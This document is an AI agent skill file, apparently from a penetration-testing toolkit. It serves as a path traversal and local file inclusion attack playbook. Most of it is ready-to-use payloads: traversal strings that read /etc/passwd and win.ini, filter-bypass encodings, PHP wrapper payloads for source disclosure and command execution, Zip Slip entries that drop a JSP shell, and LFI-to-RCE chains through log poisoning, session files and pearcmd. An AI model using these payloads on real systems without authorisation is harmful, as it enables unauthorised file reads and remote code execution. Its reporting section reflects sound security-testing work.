---
name: l-path-traversal-lfi
description: >-
  Path traversal and local file inclusion playbook. Use when filenames, paths,
  download endpoints, archive extraction, image/PDF processors, or template
  loaders can be influenced to read or include files outside the intended
  directory.
---

# SKILL: Path Traversal & LFI — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: Path manipulation fundamentals assumed known
> (`../` chains, absolute paths). Focus on filter bypass encodings, wrapper
  schemes (php://, file://, data://), archive extraction traversal
  (Zip Slip), LFI-to-RCE escalation chains, and per-context payload selection.
  For filter evasion chains and encoding tables also load
  [l-code-obfuscation-deobfuscation](../l-code-obfuscation-deobfuscation/SKILL.md)
  context; for file-write primitives see
  [l-arbitrary-write-to-rce](../l-arbitrary-write-to-rce/SKILL.md).

## 0. RELATED ROUTING

- [l-arbitrary-write-to-rce](../l-arbitrary-write-to-rce/SKILL.md) once traversal becomes a write primitive
- [l-upload-insecure-files](../l-upload-insecure-files/SKILL.md) when uploads land inside webroot
- [l-ssti-server-side-template-injection](../l-ssti-server-side-template-injection/SKILL.md) when included files are templates
- [l-injection-checking](../l-injection-checking/SKILL.md) for first-pass triage across parameters

## 1. QUICK START — First-pass payload families

| Situation | Start With | Why |
|---|---|---|
| URL/filename parameter | `../../../etc/passwd` | Fast signal, universal probe |
| Windows target | `..\..\..\windows\win.ini` | OS-specific probe |
| Filter strips `../` | `....//....//` or `..;/` | Re-builds after single-pass strip |
| URL-decode on server | `..%2f..%2f` `%2e%2e/` | Bypass naive blocklist before decode |
| Java context | `..;/` (semicolon trick) | Path param truncation in Tomcat/Jetty |
| PHP include() | `php://filter/convert.base64-encode/resource=index.php` | Read source without execution |
| Archive upload | Zip Slip `../../shell.jsp` entries | Extraction writes outside target dir |
| Null byte possible (old PHP/Java) | `%00` truncation | Legacy truncation of suffix |

## 2. ENCODING & FILTER BYPASS TABLE

| Encoding | Payload fragment | Notes |
|---|---|---|
| URL encoding | `%2e%2e%2f` / `..%2f` | Double-encode if server decodes twice: `%252e` |
| Unicode | `..%c0%af` / `..%c1%9c` | Overlong UTF-8, legacy parsers |
| Semicolon (Java) | `..;/` | Container path-parameter quirk |
| Rebuild after strip | `....//` `..././` | Single-pass filters reassemble |
| Absolute path | `/etc/passwd` | Some apps prepend but also accept absolute |
| Trailing dots/space (Win) | `file.txt. . .` | 8.3 / short name: `file~1.txt` |

## 3. PHP WRAPPERS & PROTOCOLS

```text
php://filter/convert.base64-encode/resource=<file>   read source
php://filter/read=string.rot13/resource=<file>        transform read
data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA%3D   direct include RCE (allow_url_include)
expect://id                                            command execution (expect ext)
file:///etc/passwd                                     direct scheme
zip:// / phar://                                       nested archive access
glob://                                                list paths
```

LFI to RCE escalation chains:

```text
1. Log poisoning: poison access/ssh log with PHP payload → include the log
   /var/log/apache2/access.log  /var/log/sshd.log  /proc/self/fd/N
2. Session file: payload into session var → include /var/lib/php/sessions/sess_<id>
3. /proc tricks: /proc/self/environ (UA injection), /proc/self/cmdline
4. PHP filter chain to RCE (iconv error oracle → leak char by char)
5. Pearcmd trick: ?+config-create+/usr/local/lib/php/pearcmd.php+/<?=phpinfo()?>
```

## 4. VERIFICATION

- Prefer a two-tier oracle: unreadable (403/404/empty) vs readable (known file content marker such as `root:x:` for passwd, `[fonts]` for win.ini)
- Confirm traversal with a control file inside webroot first, then step outward one directory at a time (`../` length sweep)
- Blind variant: length/time differential via huge `../` chains or nonexistent marker files

## 5. REPORTING

Record: parameter, encoded payload that worked, decoded equivalent, file read, and the filter that was bypassed. Chain-worthy findings (source disclosure, RCE) link onward via the routing table above.
